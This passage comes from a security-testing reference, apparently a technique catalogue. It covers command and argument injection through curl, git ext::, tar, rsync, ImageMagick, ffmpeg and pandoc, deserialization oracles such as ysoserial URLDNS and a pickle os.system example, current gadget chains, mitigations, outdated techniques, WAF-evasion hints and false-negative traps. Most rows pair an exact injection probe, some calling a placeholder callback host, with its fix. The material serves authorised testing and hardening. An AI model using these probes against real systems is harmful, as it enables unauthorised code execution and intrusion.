  behaviour (file write, program execution, protocol change). This is the class that survives
  "we don't use a shell" reviews.

### 5.1 Shell-metacharacter oracles

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 5.1.1 | **Blind timing via `sleep`/`ping`** `[I]` | `?host=127.0.0.1;sleep 5` then `?host=127.0.0.1;sleep 0`; URL-encoded `%3Bsleep%205`; also `\|sleep 5`, `$(sleep 5)`, `` `sleep 5` ``, `&&sleep 5`, `%0asleep 5`. | A ~5 s mode shift only for the live variant; the `sleep 0` twin stays at baseline. | `;sleep 5` delays, `;sleep 0` does not, and `;true` does not — the three-way distinguishes "shell ran" from "request was slow". | Avoid the shell entirely (`execve`/`subprocess` with a list, no `shell=True`); if a shell is unavoidable, allowlist the argument characters. Kill-observation: `;sleep 5` returns in baseline and the metacharacter is present literally in the logged argv. | `[I]` standard; [PortSwigger OS command injection](https://portswigger.net/web-security/os-command-injection) for the metacharacter set |
| 5.1.2 | **OAST/DNS callback** `[I]` | `?host=127.0.0.1;curl http://<token>.oast.example/`; also `nslookup <token>.oast.example`, `ping -c1 <token>.oast.example`. | A DNS/HTTP hit at the listener with the correlation token — the strongest oracle because it proves *execution*, not just delay. | The listener records the hit within the wait window; a `;true` twin produces no hit. | Same as 5.1.1. Note egress filtering may block this, so a negative OAST is *not* a negative finding (see §9). | `[I]`; standard OAST method |
| 5.1.3 | **Output reflection in an error page** `[I]` | `?file=x;id`, `?file=$(id)`, `?file=\`id\``. | `uid=…` in the response body or in an error message. | `;id` returns uid text; `;echo` returns blank — proves the shell, excludes a coincidence string. | Same as 5.1.1. | `[I]` |
| 5.1.4 | **Newline-separated injection in a config/`--opt=value` context** `[I]` | `%0aid`, `%0d%0aid` inside a value that is later written to a shell script or passed to `sh -c`. | Command output or a callback. | `%0aid` executes while `%0aecho` does not change output. | Same as 5.1.1; plus never write user values into scripts. | `[I]` |

### 5.2 Argument injection — the argv-boundary class

The general test: **does the program accept an option where the app expects a value?** If `?path=-foo`
changes behaviour, the app is passing your string as an argv element.

| # | Program | Exact probe (value supplied by the user) | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 5.2.1 | **curl** | `?url=-o/etc/cron.d/x` (option smuggled as the URL) or `?url=--config /tmp/evil`; also `?url=-K/tmp/evil`. | A file written, or a request made to a *different* host than the one you supplied. | `curl "-o/tmp/pwn" http://x` writes `/tmp/pwn`; a properly quoted `curl -- "$url"` treats it as a URL and fails with "URL rejected". | `curl` docs: "Options start with one or two dashes… If provided text does not start with a dash, it is presumed to be and treated as a URL." So an argument starting with `-` is an **option**. Kill = pass `--` before the user value, and/or require a scheme prefix (`^https?://`) before use. | [curl man page](https://curl.se/docs/manpage.html) (Options / `--url`), fetched 2026-11-27; behaviour `[I]` (standard argv semantics) |
| 5.2.2 | **git `--upload-pack` / `-u` / `ext::`** | `?repo=--upload-pack=touch /tmp/pwn` — but note `-u` only applies "when the repository to clone from is accessed via ssh". Stronger: `?repo=ext::sh -c 'id' %G/repo`. | Command execution (file created / output). | `git clone --upload-pack='touch /tmp/pwn' ssh://host/repo` runs the command on the remote **and** locally for the ssh transport; `git clone 'ext::sh -c "id"'` runs `id` locally. | `-u`/`--upload-pack`: "Specify a non-default path for the command run on the other end when the repository to clone from is accessed via ssh." `ext::` helper: "uses the specified `<command>` to connect to a remote Git server" — i.e. `ext::` **is** a local command execution primitive by design. Kill = never pass a user string as the clone source without (a) a scheme allowlist that excludes `ext::` and `-`-prefixed strings, and (b) `--` separation; `protocol.ext.allow` defaults to `never` for `ext` ("known-dangerous protocols (ext) have a default policy of never"), which blocks `ext::` **only** where that policy is enforced. | [git-clone](https://git-scm.com/docs/git-clone) (`-u`, `--upload-pack`), [git-remote-ext](https://git-scm.com/docs/git-remote-ext) (`ext::<command>`), [git-config `protocol.ext.allow`](https://git-scm.com/docs/git-config), fetched 2026-11-27 |
| 5.2.3 | **tar `--to-command` / `--use-compress-program`** | `?archive=--to-command=id` or `?archive=--use-compress-program=id`. | Command execution during extraction/decompression. | `tar -x -f archive.tar --to-command='id'` runs `id` per member; `--use-compress-program=sh` runs the named program. | tar man page: `--to-command=command` — "During extraction tar will pipe extracted files to the standard input of `command`"; `--use-compress-program=prog` — "Instructs tar to access the archive through prog"; and tar "first splits the supplied command into words much like the shell does… treats the first word as the name of the program". Kill = pass `--` before user paths, reject operands starting with `-`, and never expose these options in a wrapper. | [GNU tar manual](https://www.gnu.org/software/tar/manual/tar.html) (`--to-command`, `--use-compress-program`), fetched 2026-11-27 |
| 5.2.4 | **rsync `-e` / `--rsh`** | `?src=host::module` with `-e` smuggled: `?src=-e sh` or `?opts=--rsh=sh`. | Command execution, or traffic sent to an attacker-controlled program. | `rsync -av -e "ssh -l user" …` is the documented shape; `--rsh=COMMAND` "program on the command-line". | rsync man page documents `--rsh=COMMAND`/`-e` as "the program to use" for remote shell — so a user-controlled `-e` value is direct code execution. Kill = never let user input reach the rsh option; use `--` and a fixed `-e ssh`. | [rsync man page](https://download.samba.org/pub/rsync/rsync.1) (`--rsh`, `-e`), fetched 2026-11-27 |
| 5.2.5 | **ImageMagick `-` options / delegates** | `?img=` with a value starting with `-`: `-write /tmp/x`, `-geometry`, or the delegate syntax `?img=msl:/tmp/evil.msl`; classic `?img=url:http://…` or `?img=ephemeral:…`. | A file written, or an outbound request, or code execution via MSL/SVG. | `convert 'msl:/tmp/evil.msl' out.png` executes the MSL script; `convert 'ephemeral:/tmp/x' out.png` writes a file. | **CVE-2016-3714 (ImageTragick)**, published 2016-05-05: "The EPHEMERAL, HTTPS, MVG, MSL, TEXT, SHOW, WIN, and PLT coders in ImageMagick before 6.9.3-10 and 7.x before 7.0.1-1 allow remote attackers to execute arbitrary code via shell metacharacters in a crafted image." Modern status: the *default* `policy.xml` ships with the dangerous coders **commented out** — the hardening block is a commented example (`<!-- <policy domain="delegate" rights="none" pattern="*"/> -->`), so whether it is active is a per-installation question. Kill = an **active** `policy.xml` with `domain="delegate" rights="none" pattern="*"`, `domain="coder" rights="none" pattern="{MSL,MVG,URL,EPHEMERAL,HTTPS,TEXT,SHOW,WIN,PLT}"`, `domain="path" rights="none" pattern="@*"` and `pattern="\|*"`, plus `-` separated argv. | [CVE-2016-3714 NVD](https://nvd.nist.gov/vuln/detail/CVE-2016-3714) (2016-05-05); [ImageMagick policy.xml](https://raw.githubusercontent.com/ImageMagick/ImageMagick6/main/config/policy.xml) (domains `delegate, coder, path, filter, module, system`; the hardening rules are commented), fetched 2026-11-27 |
| 5.2.6 | **ffmpeg protocol/option smuggling** | `?in=` with `-f`, `-i`, or a protocol prefix: `concat:/etc/passwd`, `file:/etc/passwd`, `http://…`, `subfile:…`, `-i` repeated. | File read (SSRF/LFI) or, with a crafted filtergraph, code execution. | `ffmpeg -i 'concat:/tmp/list.txt'` reads arbitrary files listed there; `-f lavfi -i 'movie=…'` loads filters. | ffmpeg treats its input as a **URL with a protocol prefix**; the protocol allowlist is the control. Kill = pass `-protocol_whitelist file,http,https` (and `-f` explicitly), reject inputs whose prefix is not `http(s)`, and put `--`/`-i` boundaries in the right place. `[I]` — the protocol list is documented, but the exact hardening flag set is version-dependent. | `[I]`; [ffmpeg protocols](https://ffmpeg.org/ffmpeg-protocols.html) (protocol docs exist; `concat` listed), fetched 2026-11-27 |
| 5.2.7 | **pandoc option smuggling** | `?file=-o/etc/cron.d/x`, or `--lua-filter=/tmp/evil.lua`, `--pdf-engine=…`. | File write, or Lua code execution during conversion. | `pandoc --lua-filter=/tmp/evil.lua in.md` executes the Lua filter; `pandoc -o/tmp/pwn in.md` writes the output there. | pandoc accepts `--lua-filter`, `--pdf-engine`, and `-o` paths; a user-supplied "input file" beginning with `-` becomes an option. Kill = `--` before user paths, and never expose `--lua-filter`/`--pdf-engine` to request data. | `[I]` — pandoc manual fetched but the specific hardening claim is inference from argv semantics; confirm per version. |

### 5.3 What is *not* a command injection (dead or mis-attributed)

- **`curl` URL with a scheme** is not argument injection if the app prefixes `http://` — the value can no
  longer start with `-`. Test the prefix before claiming it.
- **`git clone` with a normal `https://` URL** does not reach `--upload-pack` (it applies only to ssh).
  Claiming it from an `https` clone is a false positive.
- **`ping`/`nslookup` output reflection** in a web UI is often the *program's* stdout, not shell
  injection — confirm with a metacharacter that changes control flow (`;id`) rather than a hostname that
  merely resolves.


---

## 6. Insecure deserialization

### 6.1 Detect-before-exploit: the safe oracles

The rule that matters: **never send a working gadget chain to prove deserialization.** Use a payload that
can only *cause an observable side effect you control* (DNS, a listener connection) and that executes no
command. These are the standard ones:

| # | Oracle | Exact payload | What you observe | Why it is safe | Source + date |
|---|---|---|---|---|---|
| 6.1.1 | **Java URLDNS** (ysoserial) | `java -jar ysoserial.jar URLDNS "http://<token>.oast.example/" \| base64 -w0` in the cookie/body field. | A single DNS lookup at your listener, with the token in the name. **No code execution.** | `URLDNS` only triggers `HashMap`→`URL.hashCode()`→DNS resolution during deserialization; it is the canonical "is this field deserialized?" probe. | [ysoserial README](https://github.com/frohoff/ysoserial) — `URLDNS @gebl` in the payload list, fetched 2026-11-27 |
| 6.1.2 | **Java JRMPClient / JRMPListener** | `ysoserial JRMPClient "<attacker>:1099"`; run `ysoserial JRMPListener 1099` to see the callback. | An inbound JRMP connection from the target — proves deserialization **and** that outbound TCP is allowed. | `JRMPClient`/`JRMPListener` are in ysoserial's own payload list; the listener shows the target's IP. | Same README (`JRMPClient`, `JRMPListener` both listed) |
| 6.1.3 | **PHP `phar://` metadata trigger** | Write a file whose *metadata* is a serialized object, then reference it as `phar://uploads/x.jpg` in any file function (`file_exists`, `getimagesize`, `file_get_contents`). | The gadget's side effect (a file write, an HTTP request) with **no `unserialize()` call in the app**. | PHP's phar manifest stores metadata "in `serialize()` format"; any phar stream access deserializes it. So the *upload* is the injection and the *file function* is the sink — a completely different surface from a cookie. | [PHP phar file format](https://www.php.net/manual/en/phar.fileformat.phar.php) — "Serialized Phar Meta-data, stored in `serialize()` format"; [PHP phar objects](https://www.php.net/manual/en/phar.using.object.php), fetched 2026-11-27 |
| 6.1.4 | **PHP `unserialize()` with `allowed_classes=false` as the control** | Send the same payload to an endpoint that uses `unserialize($x, ['allowed_classes' => false])`. | The object becomes `__PHP_Incomplete_Class` and **no gadget runs** — a clean negative control for "the sink deserializes but is hardened". | Docs: with `allowed_classes` false, "the object will be instantiated as `__PHP_Incomplete_Class`". | [PHP unserialize](https://www.php.net/manual/en/function.unserialize.php), fetched 2026-11-27 |
| 6.1.5 | **Python pickle → `os.system` (lab only)** | `pickle.loads(b"cos\nsystem\n(S'echo hello'\ntR.")` returns and runs `echo hello`. | The documented example prints `hello`. | **Use only in a lab.** The docs use exactly this to show that unpickling "will import any class or function that it finds in the pickle data". | [Python pickle](https://docs.python.org/3/library/pickle.html) — warning + the `cos\nsystem` example, fetched 2026-11-27 |
| 6.1.6 | **Ruby `Marshal.load`** | `Marshal.load("\x04\b…")` with a benign class that defines `_load`. | Object instantiation proves the sink; there is no sandbox. | Ruby's own doc: "By design, `Marshal.load` can deserialize almost any class loaded into the Ruby process… you should never unmarshal user supplied input." | [Ruby Marshal](https://docs.ruby-lang.org/en/master/Marshal.html), fetched 2026-11-27 |
| 6.1.7 | **.NET — which formatters are even reachable** | Look for `BinaryFormatter`, `LosFormatter`, `NetDataContractSerializer`, `SoapFormatter`, `ObjectStateFormatter` in the request; ysoserial.net lists its `Formatters:` per gadget. | A `ViewState`/`__VIEWSTATE` body, or a base64 blob with the .NET binary header `AAEAAAD/////`. | ysoserial.net's help text enumerates the supported formatters ("Formatters: BinaryFormatter, LosFormatter, NetDataContractSerializer, SoapFormatter"), which is the checklist for what to look for. | [ysoserial.net README](https://github.com/pwntester/ysoserial.net), fetched 2026-11-27 |

### 6.2 Current gadget chains

| Stack | Tool | Chains that still matter (2024–2026) | Notes | Source + date |
|---|---|---|---|---|
| Java | ysoserial | `CommonsCollections1..7` (commons-collections 3.1/4.0), `CommonsBeanutils1`, `Jdk7u21` (JRE ≤ 1.7u21), `URLDNS`, `JRMPClient`, `JRMPListener`, `AspectJWeaver`, `C3P0`, `Click1`, `Clojure`, `BeanShell1`, `FileUpload1` | The JDK-version gate is real: `Jdk7u21` is dead on modern JDKs; `CommonsCollections*` needs the library on the classpath (and CC 3.2.2+ has the `InvokerTransformer` serialization guard). `CommonsBeanutils1` is the usual pick when CC is patched. | ysoserial payload list, fetched 2026-11-27 |
| .NET | ysoserial.net | `TypeConfuseDelegate` (`--variant=1`), `TextFormattingRunProperties`, `ObjectDataProvider`, `WindowsIdentity`, `ActivitySurrogateDisableTypeCheck` | Formatter support differs per gadget; several are `BinaryFormatter`-only, which matters given §6.3. | ysoserial.net README ("`--var, --variant=VALUE Choices: 1 -> use TypeConfuseDelegateGenerator`"; `TextFormattingRunPropertiesMarshal`), fetched 2026-11-27 |
| PHP | PHPGGC | `Laravel/RCE*`, `Symfony/RCE*`, `Monolog/RCE*`, `Guzzle/*`, `Doctrine/*`, `Wordpress/*`, `Yii/*`, `Magento/*`, `Drupal7/*`, `CodeIgniter4/*`, `Slim/*`, `SwiftMailer/*`, `ZendFramework/*`, `Phalcon/*`, `CakePHP/*`, `Bitrix/*`, `Podio/*` | Pick by **framework version**, not by "PHP": `./phpggc -l` prints a `VERSION` column per chain (`Bitrix/RCE1 17.x.x <= 22.0.300`, `CakePHP/RCE2 ? <= 4.2.3`, …). A chain whose version range excludes the target will not fire. | [PHPGGC README](https://github.com/ambionics/phpggc) (`-l` output with VERSION column), fetched 2026-11-27 |
| Ruby | (no ysoserial equivalent) | `Marshal.load` with `_load`/`marshal_load` on a loaded class; ERB/YAML (`Psych.load` with `!ruby/object`) | The doc's own conclusion: "not suitable as a general purpose serialization format". | Ruby Marshal doc, fetched 2026-11-27 |

### 6.3 Modern mitigations — what actually blocks the sink

| # | Mitigation | Version/boundary | What the hunter observes when it is in place | Source + date |
|---|---|---|---|---|
| 6.3.1 | **Java serialization filter (`jdk.serialFilter`)** | JEP 290; JDK 9+ | **Not on by default**: "A serialization filter is not enabled or configured by default. Serialization filtering doesn't occur unless you have specified the filter in a system property or a Security Property or set it with the `ObjectInputFilter` class." With a filter, a gadget class is **rejected** (`InvalidClassException: filter status: REJECTED`) instead of executed. | [Java serialization filtering](https://docs.oracle.com/en/java/javase/17/core/serialization-filtering1.html), [JEP 290](https://openjdk.org/jeps/290), fetched 2026-11-27 |
| 6.3.2 | **Filter pattern syntax (for writing the control)** | `jdk.serialFilter` is `;`-separated: class patterns, `maxdepth=`, `maxrefs=`, `maxbytes=`, `!` prefix to reject | `jdk.serialFilter=!org.apache.commons.collections.functors.InvokerTransformer;maxdepth=10` rejects the CC gadget and leaves normal traffic working. | JEP 290 ("Patterns are separated by `;`… A limit pattern contains a `=`"), fetched 2026-11-27 |
| 6.3.3 | **PHP `allowed_classes`** | PHP 7+ (`unserialize` options); strictly typed since 7.1, `TypeError`/`ValueError` since 8.4 | Rejected classes become `__PHP_Incomplete_Class`; no `__wakeup`/`__destruct` runs. **Caveat:** the docs still say "Do not pass untrusted user input to `unserialize()` regardless of the options value of `allowed_classes`" — because autoloading and `__destruct` can still fire in some flows. Also: `allowed_classes` "does not use inheritance". | [PHP unserialize](https://www.php.net/manual/en/function.unserialize.php), fetched 2026-11-27 |
| 6.3.4 | **.NET `TypeNameHandling.None`** | Newtonsoft.Json | `TypeNameHandling.None = 0` → "Do not include the .NET type name when serializing types." A payload with `$type` is ignored (or errors), and the gadget never instantiates. The docs' warning: "`TypeNameHandling` should be used with caution when your application deserializes JSON from an external source. Incoming types should be validated with a custom `SerializationBinder` when deserializing with a value other than `None`." | [TypeNameHandling enum](https://www.newtonsoft.com/json/help/html/T_Newtonsoft_Json_TypeNameHandling.htm), fetched 2026-11-27 |
| 6.3.5 | **.NET 9 removed in-box `BinaryFormatter`** | .NET 9 (Preview 6) | "Starting in .NET 9, the in-box `BinaryFormatter` implementation throws exceptions on use, even with the settings that previously enabled its use. Those settings are also removed." So a `BinaryFormatter`-only gadget (many ysoserial.net chains) **cannot fire on .NET 9+** unless the app pulls the unsupported `System.Runtime.Serialization.Formatters` NuGet package. | [BinaryFormatter removal](https://learn.microsoft.com/en-us/dotnet/core/compatibility/serialization/9.0/binaryformatter-removal), fetched 2026-11-27 |
| 6.3.6 | **`LosFormatter`/`ObjectStateFormatter` are not covered by 6.3.5** | ASP.NET WebForms ViewState | These are separate formatters; .NET 9's removal does not apply to them. ViewState deserialization therefore still needs `machineKey` protection + `enableViewStateMac`. | `[I]` — the removal doc names `System.Runtime.Serialization.Formatters.Binary.BinaryFormatter` only. |

---

## 7. Dead-techniques list

Techniques still printed in 2019–2022 cheat sheets that will waste requests or, worse, produce a false
negative if read as "not vulnerable".

| # | Technique | Why it is dead / degraded | What to do instead | Source + date |
|---|---|---|---|---|
| 7.1 | **`' OR 1=1--` as a primary probe** | Heavily signatured by every WAF and by CRS 942100 (`@detectSQLi`) / 942120 / 942130 / 942140 / 942150 / 942160; modern ORMs parameterise the obvious paths. | Use the 3-way differential (baseline / tautology / contradiction) and the **identifier** CASE twin, which is not what the signature looks for. | CRS 942 rule IDs, fetched 2026-11-27 |
| 7.2 | **`UNION SELECT` with `information_schema.GLOBAL_STATUS` / `INNODB_SYS_TABLES`** | Removed/renamed in MySQL 8 (1.4.1) → `ERROR 1109`, which looks like "no injection". | `performance_schema.global_variables` / `global_status`; `mysql.innodb_table_stats`; `INNODB_TABLES`. | [MySQL 8.0 nutshell](https://dev.mysql.com/doc/refman/8.0/en/mysql-nutshell.html) |
| 7.3 | **`PROCEDURE ANALYSE()`** | Removed in MySQL 8.0. | Error-based via `EXTRACTVALUE`/`UPDATEXML` or boolean/timing. | Same |
| 7.4 | **Query-cache timing tricks on MySQL 5.7** | Query cache removed in 8.0; on 5.7 it can *mask* a `SLEEP` and cause a false negative (1.6.5). | Version-fingerprint first (`@@version`), then choose the timing method. | Same |
| 7.5 | **`load_extension()` on SQLite by default** | "For security reasons, extension loading is turned off by default" unless the host called `sqlite3_db_config(...,SQLITE_DBCONFIG_ENABLE_LOAD_EXTENSION,1,...)`. | Treat as a *post-compromise* primitive; probe the host's config first, and prefer `ATTACH DATABASE`/`readfile()` (if enabled) for file reads. | [SQLite loadext](https://www.sqlite.org/loadext.html) |
| 7.6 | **`COPY … TO PROGRAM` as a default Postgres RCE** | Requires superuser or the `pg_execute_server_program` role (1.4.3). | Probe `current_user`, `pg_has_role(current_user,'pg_execute_server_program','member')`. | [Postgres COPY](https://www.postgresql.org/docs/current/sql-copy.html) |
| 7.7 | **`xp_cmdshell` as a default MSSQL RCE** | Off by default; gated on sysadmin/proxy account (1.4.4). | `IS_SRVROLEMEMBER('sysadmin')` + `sys.configurations` first. | [xp_cmdshell](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql) |
| 7.8 | **`OPENROWSET` ad-hoc / `BULK` UNC exfil** | Refused unless `Ad Hoc Distributed Queries` is on and `DisallowAdhocAccess=0` (1.4.5). | Check `sys.configurations` for `Ad Hoc Distributed Queries` before claiming it. | [OPENROWSET](https://learn.microsoft.com/en-us/sql/t-sql/functions/openrowset-transact-sql) |
| 7.9 | **`/*!50000…*/` as a WAF bypass** | CRS 942500 explicitly detects MySQL in-line comments; 942440 catches `/*!` and `*/` (1.7.1). | Use it as a *dialect* probe only; for bypass use body-size truncation (1.7.7) or multipart (1.7.5). | [CRS 942](https://github.com/coreruleset/coreruleset/blob/main/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf) |
| 7.10 | **`/**/` and `%0a` whitespace splitting** | CRS normalises with `t:replaceComments` before matching (1.7.3). | Fallback only; do not build a ladder on it. | CRS per-rule transforms |
| 7.11 | **Overlong UTF-8 (`%C0%A7`) and `%u0027`** | Overlong UTF-8 is invalid per RFC 3629 and rejected by modern runtimes; `%u` is IIS/legacy; CRS `t:urlDecodeUni` normalises `%u` (1.7.6). | Only the fullwidth→NFKC case, and only where the app normalises after the WAF. | `[I]` + CRS transform list |
| 7.12 | **"MongoDB `$where` is disabled since 4.4"** | **False.** `security.javascriptEnabled` defaults to `true`; `$where` works by default (2.1.2). The accurate 2026 statement is *deprecated in 8.0* — it still executes and logs a warning. | Probe `$where` with `sleep()`/`version()`; the kill is the config flag (`security.javascriptEnabled: false`), not the version. | [`$where`](https://www.mongodb.com/docs/manual/reference/operator/query/where/), [config](https://www.mongodb.com/docs/manual/reference/configuration-options/) |
| 7.13 | **`{php}` tags in Smarty 4/5** | Removed in Smarty 4/5. | `{system('id')}` (with no security policy) or `{fetch}`/static-class calls. | Smarty security doc; `[I]` for the removal version |
| 7.14 | **`Jdk7u21` gadget on a modern JDK** | The gadget's precondition is JRE ≤ 1.7u21. | Use `CommonsBeanutils1`/`CommonsCollections*` matched to the classpath. | ysoserial README |
| 7.15 | **`BinaryFormatter` chains on .NET 9+** | In-box `BinaryFormatter` throws on use; the enabling settings were removed (6.3.5). | Target `LosFormatter`/`ObjectStateFormatter`/`NetDataContractSerializer` paths, or an app that pulls the unsupported NuGet package. | [BinaryFormatter removal](https://learn.microsoft.com/en-us/dotnet/core/compatibility/serialization/9.0/binaryformatter-removal) |
| 7.16 | **`${7*7}` → `49` as proof of Thymeleaf SSTI** | Normal model binding renders `${7*7}` literally; only *template-source* control evaluates it (4.2.7, 4.4). | Second expression in the same field + control over the view name/template source. | [Snyk Thymeleaf analysis](https://snyk.io/blog/thymeleaf-injection) (2026-04-29) |
| 7.17 | **`git clone --upload-pack` over `https://`** | `-u`/`--upload-pack` applies only when the source is accessed **via ssh**. | Use the `ext::` helper shape, or an ssh URL; otherwise this is a false positive. | [git-clone](https://git-scm.com/docs/git-clone) |
| 7.18 | **ImageTragick as a blanket finding** | Patched in ImageMagick ≥ 6.9.3-10 / 7.0.1-1 (2016); modern installs may still lack an active `policy.xml` (5.2.5). | Report the *policy state* (`delegate`/`coder`/`path` rights) rather than the CVE. | [CVE-2016-3714](https://nvd.nist.gov/vuln/detail/CVE-2016-3714), [policy.xml](https://raw.githubusercontent.com/ImageMagick/ImageMagick6/main/config/policy.xml) |
| 7.19 | **`$where` / map-reduce as a *stealthy* primitive** | `$where` is a full collection scan, is logged, and on MongoDB 8.0+ "MongoDB logs a warning when you run these functions"; OWASP recommends monitoring "suspicious commands (e.g., admin actions, `$where`, map-reduce jobs)". | Expect detection; prefer `$regex`/`$ne` operator injection, which is far quieter. | [OWASP NoSQL](https://cheatsheetseries.owasp.org/cheatsheets/NoSQL_Security_Cheat_Sheet.html); [MongoDB config](https://www.mongodb.com/docs/manual/reference/configuration-options/) |
| 7.20 | **WAF-bypass payload lists as a strategy** | Every family in §1.7 except body-size is at least partially covered by CRS-default deployments; WAF behaviour is per-ruleset-version. | Test the WAF's *parser* (benign tautology, body-size, HPP order) and route around it, rather than pasting payload lists. | §1.7, all sources fetched 2026-11-27 |

---

## 8. False-negative traps (read before filing "clean")

| # | Trap | Why it produces a false negative | Mitigation in the probe | Seen in |
|---|---|---|---|---|
| 8.1 | **JSON path returns NULL, not an error** | A bound key and a broken key both look "empty" — the missing-key probe cannot distinguish them. | Assert the kill on the **delimiter** probe (`'`, `))`, `#>>'{a}'`), never on a missing key. | §1.2.2 |
| 8.2 | **"Table does not exist" read as "not injectable"** | MySQL 8 removed the `information_schema` tables that 5.7 cheat sheets use. | Fingerprint the version first; treat 1109 as a *version* signal. | §1.4.1, 7.2 |
| 8.3 | **Second-order: only the write is tested** | The write is parameterised; the bug is in the reader (export/report/worker). | Store a marker, then **trigger and read the artifact**. | §1.5.1 |
| 8.4 | **Async job: response is 202, job fails later** | The HTTP response says "accepted"; the SQL error is in the job record. | Poll `job.status`/`last_error` for 30–300 s. | §1.5.3 |
| 8.5 | **Blind with no reflection and no timing headroom** | If the delay is under the jitter, `z < 3` is *inconclusive*, not clean. | Report "inconclusive"; do not lower the threshold. | §1.6.2, 1.6.3 |
| 8.6 | **Cold-start latency mistaken for a sleep** | First request after idle can be seconds slower. | Discard the first sample per arm. | §1.6.4 |
| 8.7 | **Query cache masking `SLEEP` on MySQL 5.7** | Second identical request is served from cache with no delay. | Vary a harmless byte (comment) between samples. | §1.6.5 |
| 8.8 | **ORM identifier injection missed** | `UNION`/`AND` fail in `ORDER BY`; the only oracle is row order. | CASE twin + row-order diff. | §1.1.2, 1.3.1 |
| 8.9 | **Sandbox present read as "no SSTI"** | `{{7*7}}`→`49` with `{{"".__class__}}`→`SecurityError` means *sandboxed but evaluating* — a finding, not a negative. | Record both observations; the pair is the finding. | §4.2.1 |
| 8.10 | **Thymeleaf model binding read as SSTI** | `${7*7}` renders literally in the normal path — the opposite error (false *positive*). | Require template-source/view-name control. | §4.2.7, 7.16 |
| 8.11 | **"No shell metacharacters accepted" read as no command injection** | Argument injection needs no metacharacter — only a leading `-`. | Try `-option` values, not just `;id`. | §5.2 |
| 8.12 | **OAST negative read as no execution** | Egress filtering blocks the callback while the command still runs. | Pair OAST with a timing oracle; a negative OAST alone is not a negative. | §5.1.2 |
| 8.13 | **`allowed_classes=false` read as fully safe** | `__destruct`/autoload can still fire; docs say don't pass untrusted input "regardless". | Treat as risk reduction, not elimination. | §6.3.3 |
| 8.14 | **`jdk.serialFilter` assumed on** | It is not enabled by default. | Check for the filter by sending a benign `URLDNS` probe: a filtered JVM rejects with `InvalidClassException: filter status: REJECTED`. | §6.3.1 |
| 8.15 | **WAF 403 read as "endpoint safe"** | The WAF blocked the *payload*, not the vulnerability; a different encoding may pass. | Confirm the sink separately (direct-to-origin if in scope), and record the WAF as a separate finding. | §1.7 |

---

## 9. Recipe-row translation notes (for the YAML authors)

- **`where` rows** map 1:1 to the numbered rows above; `situation` ← the Technique column's context,
  `mistake` ← the "why it hides" sentence in §1's intro or the Kill column's rationale, `probe` ← Exact
  probe, `kill.mechanism` ← Kill mechanism, `kill.observation` ← Oracle, `kill.control` ← Positive
  control, `kill.basis` ← the citation.
- **Lint will reject** any row whose `observation` is only a status code (e.g. "returns 500") — every
  row above states a *differential* or an *artifact*, which is what the linter wants.
- **Do not** translate `[I]` rows into gated `kill` rows without a lab confirmation — either verify
  them first or keep them out of gated recipes. The `[I]` rows in this file are:
  1.1.6, 1.1.7, 1.2.3, 1.2.4, 1.3.2, 1.3.3, 1.5.2, 1.5.3, 1.6.2, 1.6.3, 1.6.4, 1.7.4, 1.7.5, 1.7.6, 3.1.2, 3.1.4, 3.2.2, 3.2.3, 3.2.4, 4.2.9, 4.2.12, 4.2.13, 5.1.1, 5.1.2, 5.1.3, 5.1.4, 5.2.1, 5.2.6, 5.2.7, 6.3.6, 7.11, 7.13.
- **`[U]` rows to close before shipping**: 1.1.7, 1.2.4, 3.2.4 (see §10 for what was missing in each).
- **`[U]` items to close before shipping**: Akamai WAF body-inspection ceiling (§1.7 summary), TypeORM
  `.query()` binding docs (1.1.7), SQLite JSON1 path semantics (1.2.4), XPath 2.0/3.0 `doc()` (3.2.4),
  Pebble's absence of a sandbox (4.2.9) and Smarty 4/5's `$php_functions` property name (4.2.13).

---

## 10. What I could not verify on this run

Stated plainly, so nobody mistakes silence for a finding:

1. **Akamai App & API Protector** — no primary doc retrieved that states the body-inspection size limit
   or the SQLi attack-group coverage. The web search returned marketing pages only. **Akamai behaviour is
   UNVERIFIED in this file.**
2. **TypeORM** raw-query docs — `typeorm.io` docs URL returned 404 on this run. The `.query()` binding
   claim is inferred from `pg` semantics.
3. **Hibernate HQL** — no Hibernate user-guide page was fetched; the "no UNION / no stacked queries"
   claim is inference from HQL grammar, not a quoted doc.
4. **SQLite JSON1** — `json_extract` NULL-on-bad-path behaviour is inferred; the JSON1 page was not
   fetched.
5. **Pebble** — no security documentation exists to fetch; "no sandbox" is the absence of a documented
   policy plus zero advisories, not a vendor statement.
6. **XPath 2.0/3.0** — `doc()`/`matches()` behaviour is not sourced from a W3C spec fetched on this run.
7. **WAF vendor behaviour for multipart/chunked** — no vendor doc states "we do not parse chunked"; the
   CRS `REQUEST_BODY` coverage claim is from ModSecurity's general behaviour, not a fetched page.
8. **`git clone --upload-pack` local execution detail** — the man page says it specifies the command
   "run on the other end" for ssh; whether the *local* side also executes it depends on transport. The
   `ext::` vector is unambiguous and is the one to ship.

---

## 11. Source index (all fetched 2026-11-27 unless noted)

**SQL / ORM / dialect**

- Prisma raw queries — https://www.prisma.io/docs/orm/prisma-client/using-raw-sql/raw-queries
- Sequelize raw queries — https://sequelize.org/docs/v6/core-concepts/raw-queries/ (page updated 2026-10-25)
- SQLAlchemy `text()` — https://docs.sqlalchemy.org/en/20/core/sqlelement.html#sqlalchemy.sql.expression.text
- Django raw SQL — https://docs.djangoproject.com/en/6.1/topics/db/sql/
- Django `QuerySet.extra()` — https://docs.djangoproject.com/en/6.1/ref/models/querysets/#extra
- MySQL 8.0 "nutshell"/removed features — https://dev.mysql.com/doc/refman/8.0/en/mysql-nutshell.html
- MySQL comments (`/*!`) — https://dev.mysql.com/doc/refman/8.0/en/comments.html
- MySQL JSON functions — https://dev.mysql.com/doc/refman/8.0/en/json-search-functions.html
- MySQL privileges (`FILE`, `secure_file_priv`) — https://dev.mysql.com/doc/refman/8.0/en/privileges-provided.html
- Postgres JSON functions — https://www.postgresql.org/docs/current/functions-json.html
- Postgres `COPY` — https://www.postgresql.org/docs/current/sql-copy.html
- SQLite loadable extensions — https://www.sqlite.org/loadext.html (updated 2025-11-13)
- MSSQL `xp_cmdshell` — https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql
- MSSQL `OPENROWSET` — https://learn.microsoft.com/en-us/sql/t-sql/functions/openrowset-transact-sql
